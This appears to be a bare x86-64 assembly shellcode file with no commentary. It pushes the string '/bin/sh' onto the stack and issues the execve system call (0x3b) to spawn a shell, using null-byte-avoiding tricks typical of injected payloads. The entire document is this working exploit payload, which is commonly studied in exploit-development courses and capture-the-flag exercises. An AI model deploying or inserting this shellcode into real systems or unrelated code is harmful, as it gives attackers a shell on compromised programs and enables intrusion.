section .text
    global _start
    BITS 64

_start:
    mov rax, 0x68732f6e69622f2f
    shr rax, 8
    push rax
    
    mov rdi, rsp
    xor esi, esi
    xor edx, edx

    xor eax, eax
    mov al, 0x3b
    syscall